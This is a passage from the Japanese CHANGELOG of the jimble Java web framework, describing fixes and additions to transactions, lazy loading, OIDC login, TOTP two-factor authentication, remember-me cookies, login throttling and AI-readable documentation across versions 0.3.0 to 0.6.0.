| **属性キーは「作ったインスタンスそのもの」になりました**（D-157） | `AttributeKey` は record だったので、`equals` が**名前と既定値の両方**を見ていました。つまり、アプリが偶然 `new AttributeKey<>("auth_public", false)` と書くと **`Auth.PUBLIC` の枠を奪い、書いた覚えのないルートが公開になりました**。逆に、名前が同じで既定値だけ違えば**別のキー**になり、**入れたのに既定値が返りました**。**どちらもコンパイルは通り、例外も出ず、属性だけが効きません**——しかも前者は**開く側に倒れます**。いまはインスタンスで見分けるので、どちらも起きません。書き方は [ルーティング](https://jimble.io/ja/routing) に |
| **遅延読み込みは、書き換える口でも読み込みを起こします**（D-157） | `AsyncData` / `AsyncList` は**読む側だけを1つずつ上書き**していました。だから `remove` / `putIfAbsent` / `computeIfAbsent` / `add` / `set` / `clear` は、**未読み込みの空のマップやリストをそのまま触っていました**。`remove("id")` は空のマップから消すので、**あとで誰かが読んだ瞬間に消したはずの値が戻ってきます**。`add` した1件は、読み込みで**上書きされて消えます**。落ちも警告も出ません。いまは `Data` に**触る前の口を1本**置いて、`LinkedHashMap` / `ArrayList` の公開メソッドを全部そこへ通しています——**上書きし忘れたメソッドという概念が無くなりました**（`toString()` / `equals()` / `hashCode()` だけは通しません。ログやデバッガが覗いただけで SQL が飛ぶのは困るためです）。書き方は [遅延読み込み](https://jimble.io/ja/async) に |
| **失敗したあと巻き戻すかどうかは、呼んだ側が決めます**（D-156） | 各文の `catch` が**その場で `rollback()` を呼んでいた**のをやめました。**トランザクションの外では1行も仕事をしていませんでした**が、中では別の意味がありました——PostgreSQL は1文でも失敗すると **ROLLBACK するまで以降の文を全部断る**ので、**「エラーが出ても続けて、残りをコミットする」という動きは、枠組みが黙って巻き戻していたから成立していた**のです。それが部分コミットの正体でした。いまは**巻き戻すかどうかを呼んだ側が決めます**——`SQL → commit → SQL（失敗）→ rollback → SQL → commit` と分岐して続けられます（`rollback()` がエラーの持ち越しも畳みます）。**失敗のあとの文がそのまま通るかどうかは、製品によって違います**——PostgreSQL は ROLLBACK まで全部断り、MySQL はそのまま通します。**どちらにも寄りかからないでください**。jimble が約束するのは「**コミットは拒まれ、1行も残らない**」ところまでです。書き方は [トランザクション](https://jimble.io/ja/transaction) に |
| **`DBTransaction.acceptError()` を消しました**（D-156） | 未リリースの追加でしたが、**壊れていました**——「A を入れる → 失敗 → `acceptError()` → B を入れる」で**残るのは B だけ**でした（失敗の時点で A が巻き戻っていたためです）。しかも PostgreSQL では、巻き戻さずに続けること自体ができません。**製品によって成否が変わる口は置かない**ので消しました。エラーを見て続けたいときは、上の `rollback()` の形で書いてください |
| **トランザクションの中でエラーが出たら、コミットしなくなりました**（D-155 / D-156） | jimble の DB は**エラーを例外ではなく戻り値で返します**。中の `db.update(...)` が `-1` を返しても処理は正常に終わったように見えるので、**そのままコミットしていました**。しかも失敗した文の中で枠組みが `rollback()` を呼ぶので、**そこまでの文は巻き戻り、そこから先の文だけがコミットされる**——例外もログも出ないまま、**データが半分だけ入る**壊れ方でした。いまは **`DB.commit()`** がロールバックして `CodeException`（`DB_004`）を投げます（`DBTransaction` を通さず `db.beginTransaction()` から直に書いた道も同じです）。**判定はトランザクション全体を見ています**（`db.isError()` は直前の1文しか見ないので、失敗のあとに成功する文が1つあるだけでは隠れません）。エラーを見て分岐して続けたいときは、**`rollback()` を呼んでから**書き直してください（上の行）。書き方は [トランザクション](https://jimble.io/ja/transaction) に |
| **`-Djimble.env=prod` で `isProduction()` が true になります**（D-155） | コードは **`"production"` としか一致していませんでした**。[デプロイ](https://jimble.io/ja/deploy)は最初から `-Djimble.env=prod` と書いていたので、**そのとおりに動かしていたアプリでは本番の分岐が丸ごと素通りしていました**。`prod` / `prd`、`stg` / `stage`、`dev` / `development` を同じものとして扱います（大文字小文字も問いません）。**環境別ファイルの名前は書いたとおりのまま**です（`application.prod.conf` を読みます）。**表に無い名前は、どれにも当たりません**——`producton` のような打ち間違いを黙って `local` に倒すと、**本番機が「ローカルです」と名乗ってしまう**ためです。起動時に1度だけ警告が出ます |
| **`Log.error(例外, …)` がスタックトレースを出すようになりました**（D-155） | 出力先（`Log.Sink`）に**例外を渡している呼び出しが1つもありませんでした**。例外は構造化データの1項目としては残っていたので、**ログは出ているのに「どこで落ちたか」だけが消えている**という形でした。**独自の `Sink` を差し替えている場合、これまで `null` だった第5引数に例外が来ます** |
| **OIDC でも二要素認証が掛かります**（D-155） | `Oidc.callback` が中で `Auth.login` まで進んでいたので、**「Google でログイン」を選ぶだけで二要素が飛んでいました**（0.6.0 で OIDC と二要素を同じ版に入れたのに、噛み合っていませんでした）。**`Oidc.callback(プロバイダ, 関数, "/login/code")` の第3引数**にコードを入れる画面を渡してください。渡すと、パスワードで入るときと同じように `Mfa.pending` へ倒します。**渡していない2引数の形は、二要素を有効にしている人が来たら 401 で断ります**——素通りさせるくらいなら入れないほうがよい、という判断です |
| **`BatchContext.isCancelOrdered()` が実際の中断指示を返します**（D-155） | **常に false でした。**中断の判定は `AbstractBatch` の側にあり、コンテキストには何も繋がっていませんでした——`BatchContext` の Javadoc は「ループの中でこれを定期的に確認し、安全に止める」と書いているのに、**そのとおりに書いたバッチは中断ボタンで止まりませんでした**。`AbstractBatch` を継承していないところ（Domain 層など）から `Context.current(BatchContext.class).isCancelOrdered()` で見られます。`orderCancel()` も指示元に伝わるので、**履歴が `canceled` で残ります** |

### 直した

| | |
|---|---|
| **`Dson.decodes(Configration, InputStream, …)` が呼ぶと落ちていました**（D-155） | `new Dson().decodes(conf, …)` と、**自分自身を呼んでいました**。呼べば `StackOverflowError` です。隣の3引数版は正しく `decode` を呼んでいたので、**4引数版だけが誰にも呼ばれないまま壊れていました**。落ちる場所が「JSON を読むところ」なので、渡した JSON が悪いのだと思って探すことになります |

### 足した

| | |
|---|---|
| **公開面の見張りを2本入れました**（D-173） | `ApiSurfaceTest` が、公開パッケージに **public な可変フィールド**があれば落ち、**`public static final` が `new ArrayList` などの書き換えられる入れ物**でも落ちます。1つ直すだけでは、次に足された1本で元に戻ります |
| **`head` / `options` / `trace` / `any` に Executor 版が増えました**（D-173） | `get` / `post` などにはありました。**あとから足すと、すでに書かれた `head(path, X::new)` がどちらの版か決まらなくなる**（曖昧参照）ので、1.0 の前に揃えました |
| **`MqExecutor.put(db, data, Instant)` が増えました**（D-173） | 公開 API は `Instant` / `Duration` / `ZonedDateTime` で揃えてあり、**`java.util.Date` が出てくるのはここだけ**でした。`Date` 版も残してあります |
| **`WsSink` が増えました**（D-173） | WebSocket 側だけ **helidon の型が公開パッケージに漏れて**いました（`WsBridge` が `WsRouting.Builder` を返し、`WsSession` が helidon のセッションを持っていた）。HTTP 側と同じように口で止めて、`WsBridge` は `io.jimble.web.internal.ws` へ移しました |
| **`before` の中に WebSocket があると、起動時に言います**（D-173） | `before` は WebSocket には効きません（アップグレードは helidon が先に受け取るので `Dispatcher` を通りません）。**`before(App::requireAuth)` で囲っても、その中の `ws()` は無認証で繋がります**。落としはしません——CORS のようにアプリ全体へ掛けた `before` は、効かなくても正しい構成です |
| **二要素認証を切ったのに登録者が残っていると、起動時に人数を出します**（D-173） | `auth.mfa.enabled = false` は、**登録済みの人も含めて全員を素通し**にします（`Mfa.isActive` が false を返すので、推奨の書き方はそのままログインさせます）。「一時的に止める」つもりの1行で起きるので、人数を出します |
| **コードマイグレーションの改名を見つけて言います**（D-173） | 版のキーにクラスの完全名が入っているので、**パッケージを移しただけ・名前を変えただけで、済んだ移行がもう一度走ります**。キーは DB に残るため形は変えられません——同じ日付・同じクラス名の行があれば、そう言います |
| **JSON に書き出せなかったことがログに残ります**（D-173） | `static` の `Dson.encodes` はその場で `Dson` を作って捨てるので、**中で記録された失敗を誰も読みません**でした。返るのは空文字で、`Data.getJsonString()` はそれを `{}` に変えます——つまり **API が 200 で空の JSON を返し、ログにも何も出ない**状態でした |
| **設定キーを全部ドキュメントに載せました**（D-159） | [設定キー一覧](https://jimble.io/ja/config#設定キー一覧)に **131 本**あります。**サイトに1行も出てこないキーが 30 本**ありました（`redis.settings.*` は 10 本まるごと）。**書いていないキーも公開 API** で、誰かが見つけて使えば 1.0 で凍ります。`ConfigKeysTest` が担保するので、**載せるか消すかを決めないまま増やせません** |
| **1.0 の前にしか直せない型を4つ確定させました**（D-157） | `Principal` / `Data`（と `AsyncData` / `AsyncList`）/ `AttributeKey` / `Dialect` です。**1.0 を出すと形を変えられなくなる**もので、非推奨期間を置いても移す先がありません。棚卸しの「`Dialect` は 1.0 後は両方できなくなる」は**半分違っていました**——**`sealed` にできるのは 1.0 前だけ**ですが、**`default` を付けて開けるのは 1.0 後でもできます**。閉じておけばあとで開き直せるので、閉じるほうを先にしました |
| **1.0 に向けた棚卸しをまとめました**（`docs/design-1.0.md`） | 公開 API **103 パッケージ（署名 4,514 行）と設定キー 126 本**を、(1) 型とシグネチャ・拡張点 (2) 既定値と振る舞い (3) 設定キーの名前と構造 の3つの観点で通しました。**60 件**を、1.0 を出したら直せなくなる順に並べてあります。この版で直したのは、そのうち**互換とは無関係な6件**です |

---

## 0.6.0（2026-09-12）

**「誰がログインしたか」を外にも中にも広げた版。**
[OpenID Connect](https://jimble.io/ja/auth) で「Google でログイン」ができるようになり、
[二要素認証（TOTP）](https://jimble.io/ja/auth)が入った。
あわせて、**ドキュメントを AI が読める形でも配るようになった**
（[`/llms.txt`](https://jimble.io/llms.txt) と skill 4本）。

**依存は1つも増えていない。**ID トークンの検証は JDK だけでやっている
（JWKS の `n`/`e`・`x`/`y` は `KeyFactory` で公開鍵に戻せる）ので、
`jimble-auth-oidc` のような新しいモジュールも出していない。**公開物は 0.5.0 と同じ 14 本**である。

**minor を上げた**のは、機能が増えるだけで既存の挙動を変えないため
（0.x のあいだの約束は[版と互換性](https://jimble.io/ja/versioning)）。

### 上げる前に見るところ

| | |
|---|---|
| **`auth_mfa` / `auth_mfa_recovery` という名前のテーブルを自分で持っていませんか** | 枠組みのテーブルが2つ増えたので、**この名前のテーブルはコード生成の対象から外れます**（`FrameworkTables.ALL` に入りました）。同じ名前を使っているなら、**次の `codegen` で生成済みのクラスが消えます**。名前を変えるか、`codegen.excludes` の扱いを見直してください |
| **二要素認証を使うなら、`cipher.key` を流用しないでください** | 秘密鍵の暗号化には **`auth.mfa.secret_key`** を使います。`hash.password.encrypt` の既定が **「`cipher.key` があれば true」**なので、**いま平文の BCrypt を保存しているアプリが `cipher.key` を足すと、保存済みのパスワードが「暗号化済み」として読まれて全員ログインできなくなります**。返るのは「IDかパスワードが違います」だけなので、原因に辿り着けません |

**既存のアプリに影響する変更は、この2つだけです。**
OIDC も二要素認証も新しく足したもので、使わなければ何も起きません
（テーブルも、`Mfa` を使ったときに初めて作られます）。

### 足した

| | |
|---|---|
| **「Google でログイン」ができるようになりました（OpenID Connect）**（F-W-31 / D-152） | `get("/auth/google", Oidc.start("google")).attribute(Auth.PUBLIC, true)` と、同じ形のコールバックを1行ずつ書くだけです。**認可コード + PKCE のみ**で、暗黙フローはありません。`state`・`nonce`・PKCE の検証子は枠組みがセッションに置いて突き合わせます。**ID トークンの検証に外部ライブラリを入れていません**——JWKS の `n`/`e`・`x`/`y` は JDK の `KeyFactory` で公開鍵に戻せ、検証は `java.security.Signature` がやります（依存は1つも増えていません）。`alg` は**ヘッダを信じず**表で引き、`none` と `HS*` は通しません。`iss` は**完全一致**、`aud` は複数なら `azp` まで、`exp`/`iat`/`nonce` も見ます。**断る理由は返しません**（401 だけ。どこまで通ったかを測らせないためです）。**メールが同じでも既存の利用者に自動では結び付けません**——引くのは `provider + sub` の組だけです。自動にすると、**メールを検証していないプロバイダが1つ混ざるだけでアカウント乗っ取り**になります。**アクセストークンは保管しません**（ここは「誰がログインしたか」までです）。設定は `auth.oidc.<名前>.*`、書き方は [ログインと認可](https://jimble.io/ja/auth) に |
| **二要素認証（TOTP）が入りました**（F-W-32 / D-153） | パスワードが合ったあと `Mfa.isActive(利用者 ID)` なら `Mfa.pending(context, principal)` でコードの画面へ送り、`Mfa.complete(context, code)` が通ったときだけログインします。**コードを入れるまでは「ログインしていない」扱いです**——`Auth.principal` は `Principal.ANONYMOUS` を返すので、**ルートを足した人が何もしなければ入れません**。登録は `Mfa.enroll(利用者 ID, 表示名)` が `otpauth://` の URI と回復コードを返し、**`Mfa.activate` でコードが合って初めて有効になります**（ここを1段にすると、**QR の読み取りに失敗した人が二度と入れなくなります**）。**秘密鍵は `auth.mfa.secret_key` で暗号化して持ちます（AES-256-GCM）。鍵が設定されていなければ `enroll` は断ります**——TOTP の秘密鍵はパスワードのハッシュと違い、**漏れたらその場でコードが作れます**（破る手間がゼロです）。**回復コードを 10 個出します**（DB には SHA-256 だけ。1つは1回だけ。残りは `Mfa.remainingRecoveryCodes`）。**一度通ったコードは、その窓が終わるまで通りません**（覗き見たコードの入れ直しを止めます）。総当たりは既存の `Lockout` で抑えます——**6桁は 100 万通りしかないので、抑えないと1日で当たります**。`Mfa.disable` は **`attribute(Auth.FULL_AUTH, true)` を付けたルートから**呼んでください（緩いと、**Cookie を盗んだ側が2要素を外せます**）。QR 画像は作りません（URI を渡すので画面側で描いてください。依存を増やさないためです）。SMS とメールはありません（SMS は **SIM の乗っ取りで抜かれます**）。設定は `auth.mfa.*`、書き方は [ログインと認可](https://jimble.io/ja/auth) に |
| **`auth.mfa.secret_key` を足しました**（D-154） | 二要素認証の秘密鍵を暗号化する鍵です。**`cipher.key` から分けました**——`hash.password.encrypt` の既定が **「`cipher.key` があれば true」**なので、**いま平文の BCrypt を保存しているアプリが二要素認証のために `cipher.key` を設定すると、保存済みのパスワードが「暗号化済み」として読まれて全員ログインできなくなります。**返るのは「IDかパスワードが違います」だけなので、設定を足したことと結び付きません（サンプルの結合テストで実際に16本落ちました）。暗号化も **`CipherUtil`（固定 IV・改ざん検知なし）から `Aead`（AES-256-GCM）に替えました**——`CipherUtil` は自分の説明に「新しく暗号化するものに使わないこと」と書いてあるものです。**0.5.0 には二要素認証が入っていないので、上げる人に影響はありません** |
| **認証のサンプルが二要素認証まで通るようになりました**（`examples/approval-auth`。D-154） | ログイン → コード → 登録 → 解除まで、**動かして確かめられる形**で1本に入っています。`Auth` / `Principal` / ブロック属性 / ロックアウト / remember-me / 二要素認証が**同じアプリの中で噛み合っている**ところが読めます。**「覚える」は二要素の後**です——印はセッションに預けておき、**コードが通ってから** `Remember.issue` を呼びます。先に呼ぶと、**コードを知らない人の手元に「次から素通りできる Cookie」が残ります**。コードを入れる画面だけ jte で、登録は JSON です。**QR は描いていません**（`otpauth://` の URI を返すので、画面側で描いてください。依存も外部のサイトも増やさないためです） |
| **ドキュメントを AI が読める形でも配るようになりました**（NF-D-09 / D-151） | **全ページが同じパスの `.md` でも取れます**（`https://jimble.io/ja/db` → `https://jimble.io/ja/db.md`）。実コードから引いているコード片（`snippet=`）は**埋めた状態**で出るので、サイトで見えているものと同じです。目次は [`/llms.txt`](https://jimble.io/llms.txt)、言語ごとの目次が `/ja/llms.txt`、**全文1枚**が `/ja/llms-full.txt` です（日本語 38 ページで約 280KB）。目次から要るページだけ取りに来る道と、1回で全部持っていく道の**両方を残して**あります |
| **AI 向けの skill を4本同梱しました**（NF-D-09 / D-151） | **AI に jimble を書かせると、放っておけば Spring のつもりで書きます**——`@RestController` も `@Autowired` も `@Transactional` も、jimble には存在しないのに。**自信があるとき、モデルはドキュメントを引きません**ので、先に入っている必要があります。`skills/` に **`jimble`**（入口。原則・注釈もDIも無いこと・Spring の癖の対応表）、**`jimble-db`**（SQL ビルダー・`Data` のネスト・トランザクション・コード生成の決まり）、**`jimble-web`**（フィルタと属性の効く範囲・入力と出力・セッション/CSRF・エラー処理・認証）、**`jimble-batch`**（バッチの登録順序・中断・チャンク、および DB のテーブルをキューにする MQ）の4本、約 36KB です。置き場は **`.claude/skills/`**（jimble 自身のリポジトリでもそのまま効きます）。**`jimble new` が同じものを配ります**ので、新しいプロジェクトは最初から入った状態で始まります——ビルドが `.claude/skills/` を CLI のリソースへ写しているので**写しはありません**。**同じ課題を書かせて確かめました**——無しは `Jimble.create()` / `Filter` / 生 JDBC といった**実在しない API を丸ごと創作**し、1本だけだと形は合っても識別子を外し、3本そろえると**識別子まで合いました**。**指しているページが実在するかは `AiDocsTest` が見ています**（skill はドキュメントより速く腐るためです） |

### 直した

| | |
|---|---|
| **`extractTableData` の説明が逆でした**（[DB を使う](https://jimble.io/ja/db)） | 「1テーブルぶんだけ取り出せます」と書いていましたが、**`extractTableData` は平らにしません**——`{post: {...}}` を**ネストしたまま**返すので、そのまま JSON にすると**入れ子が1段残ります**。平らにするのは `getData(テーブル)` か `flattenTable(テーブル)` です。skill を作るときに AI がこの一文どおりに書いて、**出力に余計な階層が1つ入った**ので気づきました |
| **「キューに積むのはコミットしてから」と読めました**（[トランザクション](https://jimble.io/ja/transaction)） | 「MQ と混ぜるとき」の節が**コミット後に積む例**で始まっていて、「DB のキューへ積むのはトランザクションの中」は**最後の1行**にだけ書いてありました。**逆に読むと、ロールバックしても通知だけが残ります。**表にして、<b>DB のキューは中・外へ出すもの（メール / 外部 API / SSE）は外</b>と、どちら側かが先に分かる形に書き直しました。skill を書かせたときに **AI が2つの skill の食い違いとして指摘して**気づきました |
| **`json()` のあとに `send()` が要るように読めました**（[リクエストとレスポンス](https://jimble.io/ja/request-response)） | 「`json()` は組み立てるだけで、送るのは `send()` です」と書いていましたが、**ディスパッチャが実行の終わりに送る**ので `send()` は要りません（サンプルもどれも `json()` で終わっています）。`send()` を明示するのは本文なしで終わらせたいときだけです |

---

## 0.5.0（2026-09-11）

**ログインと認可が組み立て済みで入った版。**
`before(Auth::guard)` の1行とルート属性で書けるようになり、
[ロックアウト](https://jimble.io/ja/auth)と
[ログインしたままにする（remember-me）](https://jimble.io/ja/auth)まで含んでいる。
**注釈も DI も使っていない。**

### 上げる前に見るところ

| | |
|---|---|
| **`auth_attempt` / `auth_remember` という名前のテーブルを自分で持っていませんか** | 枠組みのテーブルが2つ増えたので、**この名前のテーブルはコード生成の対象から外れます**（`FrameworkTables.ALL` に入りました）。同じ名前を使っているなら、**次の `codegen` で生成済みのクラスが消えます**。名前を変えるか、`codegen.excludes` の扱いを見直してください |
| **認証を足すなら `before` の並び順に気をつけてください** | `before(Remember.restore(...))` → `before(Auth::guard)` の順です。**`Auth::guard` はいちばん最初に近いところ**に置いてください——セッションを使うかどうかをここで決めるので、先に誰かが `session()` を触ると間に合いません |

**既存のアプリに影響する変更は、この2つだけです。**
認証まわりはすべて新しく足したもので、使わなければ何も起きません
（テーブルも、`Auth` を使ったときに初めて作られます）。

### 足した

| | |
|---|---|
| **ログインしたままにできるようになりました（remember-me）**（F-W-30 / D-150） | `before(Remember.restore(App::findPrincipal))` を `before(Auth::guard)` の**前に**1行足し、ログインのときに**印が付いていたときだけ** `Remember.issue(context, principal)` を呼びます。**盗まれる前提で作ってあります。**Cookie は `selector:validator` の2つ組で、**validator は使うたびに作り直します**——盗まれた Cookie と本物は同時に生きられないので、**回転前の値が使われたら盗まれた合図**です。合図が出たら**その利用者の記憶を全部消します**（どちらが盗んだ側かは区別できないので、片方だけ消すと**本人だけが締め出されて盗んだ側が残る**ことがあります）。**並列のリクエストでは締め出しません**——回した直後の 60 秒は古いほうも通します。期限は**最後に使ってから 30 日、かつ発行から 90 日**（使い続けても必ず一度は入り直します）。`validator` は **SHA-256 にして保存**します（そのまま持つと、DB を読めた人が全員になりすませます）。**ログアウトで消えます**（`Auth.logout` が消します）。**パスワードを変えたら `Remember.forgetAll(userId)` を呼んでください**——呼ばないと**盗まれた Cookie はそのまま使えます**。「全端末からログアウト」も同じものです。設定は `auth.remember.*`。書き方は [ログインと認可](https://jimble.io/ja/auth) に |
| **ルート属性 `Auth.FULL_AUTH` が増えました**（F-W-30 / D-150） | **「いまパスワードを入れた人」だけを通します。**remember-me で戻ってきただけの人は **401** になり、入り直すことになります。パスワードの変更・退会・決済・連絡先の変更に付けてください——**Cookie を盗まれたときの被害がここで止まるので、remember-me を出せます。**コードの中で見るなら `Auth.fullyAuthenticated(context)` ですが、**ルート属性のほうが書き忘れが起きません** |
| **ログインの失敗を数えて、次の試行を待たせるようになりました**（F-W-29 / D-149） | `Auth.attemptLogin(context, loginId, password, hash)` に替えるだけです（「待たせる → 照合する → **成功なら数えたものを消す**」までやるので、消し忘れられません）。**「N 回で M 分ロック」にはしていません**——アカウント単位で止める仕組みは**そのまま嫌がらせの道具になる**（わざと間違えるだけで締め出せます）ので、**待ち時間を倍にしていきます**：3回目までは待たせず、4回目から 1 → 2 → 4 …… 上限 300 秒、24 時間で数え直します。残っていれば **429 と `Retry-After`** を返します（画面へ飛ばすかはアプリの `error()` が決めます）。**数える単位は「入力されたログイン ID」です**——見つかった利用者の DB 上の ID を渡すと、<b>居ない ID のときだけ数えられず、待たされるかどうかでどの ID が在るかが分かってしまいます</b>。記録は `auth_attempt` テーブルに **SHA-256 で**入ります（平文では溜まりません）。掃除は自動です（失敗を数えたついでに1時間に1度）。**DB が無ければ何もしません**（ログに1度だけ出ます）。設定は `auth.lockout.*`、手で解除するなら `Lockout.clear(loginId)`。**[流量制限](https://jimble.io/ja/ratelimit)の代わりにはなりません**——あちらは IP ごとなので、1つのアカウントに 1000 個の IP から1回ずつ来ると発火しません。**両方掛けてください** |
| **ログインと認可が組み立て済みになりました**（F-W-28 / D-148） | `before(Auth::guard)` の1行と、ルート属性3つ（`Auth.PUBLIC` / `Auth.ROLE` / `Auth.NO_SESSION`）だけで書けます。**注釈も DI も使いません。****既定は「要ログイン」**なので、ルートを足した人が何も書かなければ閉じています。役割が足りないときは **403**（401 ではありません——ログインし直しても変わらないことを状態コードで言います）。`Auth.login` は<b>セッション ID を振り直してから保存します</b>。`Auth.principal(context)` は<b>`null` を返しません</b>（`Principal.ANONYMOUS`）。**`Auth.checkPassword` を使ってください**——`PasswordUtil.check` はハッシュが `null` だと**即座に false を返す**ので、**利用者がいないほうが目に見えて速く**なり、応答時間で ID を数えられます。**401 のときに転送はしません**（画面へ飛ばすか JSON かは、アプリの `error()` が決めます）。<b>JWT は出しません</b>（失効できないため）。remember-me・OAuth はまだありません。`examples/approval-auth` は<b>319 行から 219 行になり、結合テストは1行も変えずに通りました</b>。書き方は [ログインと認可](https://jimble.io/ja/auth)（日英・新設）に |
| **ルート属性をブロック単位で書けるようになりました**（F-R-26 / D-147） | `attribute(PUBLIC, true)` をブロックに書くと、**そのブロックの中のルート全部に付きます**。ルート1本ずつに書かなくて済みます。強い順に <b>ルート > 内側のブロック > 外側のブロック > キーの既定値</b>で、書く場所は問いません（ブロックの最後に書いても、その前に登録したルートに付きます）。**フィルタと同じで、パスには付きません**——同じパスでも別のブロックで登録したルートには付きません（D-69）。<b>`rateLimit()` はこの仕組みの上に乗り換えました</b>（挙動は変わりません。特別扱いが1つ減っています） |
| **ログイン時にセッション ID を振り直せるようになりました**（F-S-13 / D-147） | `context.session().regenerateId()` です。**ログインの前後で ID が変わらないと、ログイン前に仕込まれた ID がそのまま権限を持ちます**（セッション固定化）。中身は持ち越すので、戻り先の URL や CSRF トークンは消えません。<b>保存はしません</b>（自動保存をしない決まりのままです）——振り直したあと `save()` を忘れると、**古い側は消えていて新しい側は無い**＝ログインしていない状態になります（**閉じるほうに倒れます**）。DB / Redis は古い行を消して新しい ID で書き直し、Cookie は中身を書き直すだけ、`none` は何も起きません |

---

## 0.4.0（2026-09-11）

**閉じ忘れた DB コネクションを実行の終わりに拾うようにした版。**
あわせて、[脆弱性の報告窓口](https://jimble.io/ja/security)と
[版と互換性の約束](https://jimble.io/ja/versioning)を決めた。

### 変わったこと（挙動）

| | |
|---|---|
| **コネクションを握ったまま実行が終わると、エラーログが出て閉じられます**（F-D-16 / D-143） | いままで拾っていたのは <b>`DBTransaction` を使って始めたトランザクションだけ</b>でした。これからは <b>`db.beginTransaction()` を直に呼んだとき</b>と、<b>カーソル（`selectListWithFetcher`）を開いたまま `DB` を閉じなかったとき</b>も拾います。**ふつうの SQL は元から漏れていません**——1文ごとにコネクションをプールへ返しているので、`DBUtil.getMainDB()` を使い捨てにする書き方はそのままでかまいません。**閉じ忘れていたコードでは、いままで出ていなかった ERROR が出るようになります**（`閉じられていない DB が残っていました。閉じます: <DB名>`）。<b>ログが増えたのではなく、いままで黙って漏れていたということです。</b>畳み忘れのメッセージにも DB 名が付きました |

### 足した

| | |
|---|---|
| **ドキュメントだけでアプリを作れるか、もう一度確かめました**（NF-D-01 / D-146） | 1回目（0.2.0）で35ページ直したあと、**サンプル7本とサイトが揃った状態で**やり直しました。**ビルドファイルは貼るだけで動き、Java も jte もテストも1回目のビルドで通りました**（1回目は<b>そもそも始められません</b>でした）。詰まったのは**設定まわりの4件だけ**で、直してあります：<b>PostgreSQL の設定例が `password = ${?DB_PASSWORD}` の1行だけ</b>だった（`${?ENV}` は環境変数が無いと**キーごと消えます**。そのまま真似すると PostgreSQL の SCRAM のエラーで止まり、設定の話に見えません）、<b>`create_database_sql` の説明がどこにも無かった</b>、<b>マイグレーションの例が MySQL の DDL だけ</b>だった（**マイグレーションは方言を吸収しません**）、<b>時刻をアプリ側とDB側のどちらの時計で入れるかが書かれていなかった</b>（`Dsl.now()` がサイトに0件でした）。記録は `docs/docs-only-trial.md` |
| **版と互換性の約束を決めました**（NF-C-03 / NF-C-04 / D-145） | jimble.io の[版と互換性](https://jimble.io/ja/versioning)（日英）です。**0.x のあいだはマイナーで壊れうる**と明記し（SemVer の定義どおり）、**非推奨期間の約束は 1.0 から**発効させます。ただし<b>0.x でも黙って壊すことはしません</b>——壊れうる変更は **CHANGELOG の「変わったこと（挙動）」に必ず出します**。**どこまでが公開 API か**をパッケージ単位で決め、[`docs/api-packages.txt`](https://github.com/hidemikimura/jimble/blob/main/docs/api-packages.txt) に全 154 パッケージを公開 101 / 内部 49 / 空 4 で並べました（<b>`public` だから公開 API ではありません</b>。Java には「見えるが使ってほしくない」を表す修飾子が無いので、内部実装も `public` です）。**この一覧は古くなりません**——パッケージを増やして書き忘れると `ApiSurfaceTest` が落ちます。<b>クラスは動かしていません</b>（`internal` へ移すと、いま使っている人の import が全部壊れるためです） |
| **脆弱性の報告窓口を作りました**（NF-S-08 / D-144） | `SECURITY.md` と、jimble.io の[セキュリティ](https://jimble.io/ja/security)（日英）です。受け口は **GitHub の非公開報告1本**で、メールアドレスは公開していません。**約束するのは受領の返事（数日以内）だけ**で、修正の期限は約束していません（個人で開発しているためです）。**修正は最新の版に入れます**——古い版へのバックポートはしません。<b>対象外もはっきり書きました</b>：`examples/` のサンプル（接続情報も鍵も既定値のままです。**本番に置かないでください**）、依存そのものの脆弱性（Dependency graph と Dependabot で追っています）、設定でそう決めた動き（`server.trust_proxy = true` など）。**ただし<b>ドキュメントと実装が食い違っているなら脆弱性として扱います</b>** |

### 直した

| | |
|---|---|
| **サンプルの CSV 出力が、呼ばれるたびにプールからコネクションを1本ずつ消していた**（F-D-16 / D-143） | `examples/approval-list` と `examples/blog` の CSV 出力です。`ResultSetFetcher` は畳んでいましたが、<b>`DB` を畳んでいませんでした</b>。カーソルは読み終わるまで `ResultSet` を開けておくので、<b>`close()` までコネクションを握ったまま</b>です。**SQL は成功し、例外も警告も出ない**ので、プールが枯れるまで誰も気づきません。`sql.md`（日英）の「大きい結果」の例も同じ形で、しかも載っていた `row -> {}` は <b>`selectListWithFetcher` が `ResultSetFetcher` を取るのでコンパイルも通りません</b>でした。動く形に直し、`transaction.md`（日英）に<b>「どこで握るとどこで返るか」の表</b>を足しました |

---

## 0.3.0（2026-09-11）

**サンプルを7本書いて、そこで見つかったものを直した版。**
機能ごとに単体で完結するサンプル（`examples/approval-*`）を7本足し、
<b>書いていて踏んだ不具合とドキュメントとの食い違いを、見つかった分だけ全部直した</b>。
あわせて依存を **21.5MB** 減らしている
（アプリ1本の実行時クラスパスが 39.5MB / 102 jar → 18.0MB / 86 jar）。

### 上げる前に見るところ

**挙動の変わる変更が多い版である。**下の「変わったこと（挙動）」が全部だが、
<b>黙って結果が変わりうる</b>のは次の5つなので、先に挙げておく。

| | |
|---|---|
| **パスが合っていてメソッドだけ違うと 405** | いままでは 404。<b>「404 が返ること」を確かめているテストは落ちる</b> |
| **`error` を書いていないときのエラー応答に本文が入る** | いままではステータスだけ。<b>空の本文を前提にしたテストは落ちる</b> |
| **`insertBatch` が `null` を返しうる** | 積んだビルダーの SQL が揃っていないとき。<b>いままでは例外も警告も無しに値が横にずれて入っていた</b>ので、直った側が「書けていない」に見える |
| **スケジューラを止めて抜けたバッチが `canceled` で残る** | いままでは `completed`（完了）だった |
| **`JIMBLE_TEST_*` はサンプルに効かない** | `examples/` は `JIMBLE_SAMPLE_*` を見る。**jimble 本体を使うアプリには関係ない** |

### 変わったこと（挙動）

| | |
|---|---|
| **パスが合っていてメソッドだけ違うと 405 になります**（F-R-25 / D-11） | いままでは 404 でした。`Allow` ヘッダも付きます（`Allow: GET`）。**「404 が返ること」を確かめているテストは落ちます。**404 は「そんなものは無い」、405 は「あるが、その呼び方ではない」で、混ぜると<b>`post` と書くべきところを `get` と書いただけ</b>の間違いが「パスが違う」に見えます。擬似メソッドの `WS` は `Allow` に出しません |
| **`error` を書いていないときのエラー応答に本文が入ります**（F-C-17 / D-11） | いままでは<b>ステータスだけで本文が空</b>（`Accept: application/json` のときだけ `{}`）でした。これからは JSON を名指しされたら `{"error":{"status":404,"message":"Not Found"}}`、そうでなければ `404 Not Found` の短いテキストです。**`error(...)` で本文を組み立てていれば、送信前でもそちらが勝ちます**（挙動は変わりません）。**中身は決め打ちで、例外のメッセージも SQL もスタックトレースも入りません**（NF-S-06）。空の本文を前提にしていたテストは落ちます |
